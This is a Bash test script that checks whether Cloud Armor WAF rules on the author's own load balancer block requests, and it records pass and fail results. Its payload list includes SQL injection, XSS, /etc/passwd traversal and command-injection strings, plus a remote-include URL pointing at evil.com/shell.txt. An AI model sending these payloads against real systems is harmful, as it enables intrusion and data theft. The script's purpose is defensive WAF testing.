#!/bin/bash

# Test Cloud Armor WAF rules - Continuous Mode
# This script continuously sends random attack patterns to generate WAF events

# Configuration
PROJECT_ID="primal-carport-153214"
LB_NAME="gaig-pdf-lb"

# Mode: single or continuous
MODE="${1:-single}"
# Traffic type: mixed, attacks, or normal
TRAFFIC_TYPE="${2:-mixed}"

# Colors
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
CYAN='\033[0;36m'
NC='\033[0m'

# Counters
TOTAL_REQUESTS=0
BLOCKED_REQUESTS=0
ALLOWED_REQUESTS=0
declare -A ATTACK_COUNTS

echo -e "${GREEN}================================================================${NC}"
echo -e "${GREEN}Cloud Armor WAF Testing - $([ "$MODE" = "continuous" ] && echo "CONTINUOUS MODE" || echo "SINGLE RUN")${NC}"
echo -e "${GREEN}================================================================${NC}"
echo ""

# Set project
gcloud config set project $PROJECT_ID 2>/dev/null

# Get Load Balancer IP
LB_IP=$(gcloud compute addresses describe ${LB_NAME}-ip --global --format="get(address)" 2>/dev/null || echo "")

if [ -z "$LB_IP" ]; then
    echo -e "${RED}Error: Load Balancer IP not found${NC}"
    echo -e "${RED}Please run ./setup-lb-armor.sh first${NC}"
    exit 1
fi

LB_URL="https://$LB_IP"

echo -e "${YELLOW}Testing against: $LB_URL${NC}"
echo ""

if [ "$MODE" = "continuous" ]; then
    echo -e "${CYAN}Running in CONTINUOUS mode - Press Ctrl+C to stop${NC}"
    case "$TRAFFIC_TYPE" in
        normal)
            echo -e "${BLUE}Generating NORMAL traffic only...${NC}"
            ;;
        attacks)
            echo -e "${BLUE}Generating ATTACK traffic only...${NC}"
            ;;
        *)
            echo -e "${BLUE}Generating MIXED traffic (random attacks and normal requests)...${NC}"
            ;;
    esac
    echo ""
fi

# Define attack types with names, URLs, and expected codes
declare -a ATTACKS=(
    "Normal|/|200"
    "SQL Injection|/?id=1%27%20OR%20%271%27%3D%271|403"
    "XSS|/?q=%3Cscript%3Ealert%28%27xss%27%29%3C%2Fscript%3E|403"
    "LFI|/?file=../../../etc/passwd|403"
    "RCE|/?cmd=cat%20%2Fetc%2Fpasswd|403"
    "RFI|/?page=http://evil.com/shell.txt|403"
    "PHP Injection|/?page=php://input|403"
    "Scanner|/?test=nikto|403"
)

# Function to send a random attack
send_random_attack() {
    # Pick attack based on traffic type
    case "$TRAFFIC_TYPE" in
        normal)
            ATTACK_INDEX=0  # Always normal request
            ;;
        attacks)
            ATTACK_INDEX=$((RANDOM % 7 + 1))  # Random attack (skip index 0 which is normal)
            ;;
        *)
            # Mixed: 20% normal, 80% attacks
            if [ $((RANDOM % 10)) -lt 2 ]; then
                ATTACK_INDEX=0  # Normal request
            else
                ATTACK_INDEX=$((RANDOM % 7 + 1))  # Random attack
            fi
            ;;
    esac

    ATTACK_INFO="${ATTACKS[$ATTACK_INDEX]}"
    ATTACK_NAME=$(echo "$ATTACK_INFO" | cut -d'|' -f1)
    ATTACK_URL=$(echo "$ATTACK_INFO" | cut -d'|' -f2)
    EXPECTED_CODE=$(echo "$ATTACK_INFO" | cut -d'|' -f3)

    # Send request
    if [ "$ATTACK_NAME" = "Invalid Method" ]; then
        HTTP_CODE=$(curl -k -s -o /dev/null -w "%{http_code}" -X TRACE "$LB_URL$ATTACK_URL" 2>/dev/null || echo "000")
    else
        HTTP_CODE=$(curl -k -s -o /dev/null -w "%{http_code}" "$LB_URL$ATTACK_URL" 2>/dev/null || echo "000")
    fi

    ((TOTAL_REQUESTS++))

    # Update counters
    if [ "$HTTP_CODE" = "403" ]; then
        ((BLOCKED_REQUESTS++))
        STATUS="${RED}BLOCKED${NC}"
    elif [ "$HTTP_CODE" = "200" ]; then
        ((ALLOWED_REQUESTS++))
        STATUS="${GREEN}ALLOWED${NC}"
    else
        STATUS="${YELLOW}OTHER${NC}"
    fi

    # Track attack type counts (use sanitized key)
    ATTACK_KEY=$(echo "$ATTACK_NAME" | tr ' ' '_')
    CURRENT_COUNT=${ATTACK_COUNTS[$ATTACK_KEY]:-0}
    ATTACK_COUNTS[$ATTACK_KEY]=$((CURRENT_COUNT + 1))

    # Print result
    if [ "$MODE" = "continuous" ]; then
        printf "\r[%s] %-20s -> %s (Total: %d, Blocked: %d, Allowed: %d)" \
            "$(date +%H:%M:%S)" "$ATTACK_NAME" "$(echo -e $STATUS)" "$TOTAL_REQUESTS" "$BLOCKED_REQUESTS" "$ALLOWED_REQUESTS"
    else
        if [ "$HTTP_CODE" = "$EXPECTED_CODE" ]; then
            echo -e "${GREEN}✓ PASS${NC} - $ATTACK_NAME ($HTTP_CODE)"
        else
            echo -e "${RED}✗ FAIL${NC} - $ATTACK_NAME (Expected $EXPECTED_CODE, got $HTTP_CODE)"
        fi
    fi
}

# Function to show statistics
show_stats() {
    echo ""
    echo ""
    echo -e "${GREEN}================================================================${NC}"
    echo -e "${GREEN}WAF Testing Statistics${NC}"
    echo -e "${GREEN}================================================================${NC}"
    echo -e "${CYAN}Total Requests:${NC} $TOTAL_REQUESTS"
    echo -e "${RED}Blocked (403):${NC} $BLOCKED_REQUESTS"
    echo -e "${GREEN}Allowed (200):${NC} $ALLOWED_REQUESTS"
    echo ""
    echo -e "${YELLOW}Attack Distribution:${NC}"
    for attack in "${!ATTACK_COUNTS[@]}"; do
        # Convert key back to readable format
        READABLE_NAME=$(echo "$attack" | tr '_' ' ')
        printf "  %-20s : %d requests\n" "$READABLE_NAME" "${ATTACK_COUNTS[$attack]}"
    done
    echo ""
}

# Trap Ctrl+C to show stats before exit
trap 'show_stats; exit 0' INT TERM

# Main execution
if [ "$MODE" = "continuous" ]; then
    # Continuous mode
    while true; do
        send_random_attack
        # Random delay between 0.5 and 2 seconds
        sleep $(echo "scale=2; $(( RANDOM % 15 + 5 )) / 10" | bc)
    done
else
    # Single run mode - test all attacks once
    echo -e "${YELLOW}Running single test of all attack types...${NC}"
    echo ""

    for i in "${!ATTACKS[@]}"; do
        ATTACK_INDEX=$i
        ATTACK_INFO="${ATTACKS[$ATTACK_INDEX]}"
        ATTACK_NAME=$(echo "$ATTACK_INFO" | cut -d'|' -f1)
        ATTACK_URL=$(echo "$ATTACK_INFO" | cut -d'|' -f2)
        EXPECTED_CODE=$(echo "$ATTACK_INFO" | cut -d'|' -f3)

        echo -e "${YELLOW}Test $((i+1)): $ATTACK_NAME${NC}"
        send_random_attack
        sleep 0.5
    done

    echo ""
    echo -e "${GREEN}================================================================${NC}"
    echo -e "${GREEN}WAF Testing Complete${NC}"
    echo -e "${GREEN}================================================================${NC}"
    echo ""
    echo -e "${YELLOW}Usage:${NC}"
    echo "  Single run:           ./test-waf.sh"
    echo "  Continuous (mixed):   ./test-waf.sh continuous"
    echo "  Continuous (attacks): ./test-waf.sh continuous attacks"
    echo "  Continuous (normal):  ./test-waf.sh continuous normal"
    echo ""
    echo -e "${YELLOW}To view Cloud Armor logs:${NC}"
    echo "gcloud logging read 'resource.type=\"http_load_balancer\"' --limit 50 --format json"
    echo ""
    echo -e "${YELLOW}To view blocked requests:${NC}"
    echo "gcloud logging read 'resource.type=\"http_load_balancer\" AND jsonPayload.enforcedSecurityPolicy.name=\"gaig-pdf-armor-policy\"' --limit 20"
    echo ""
fi
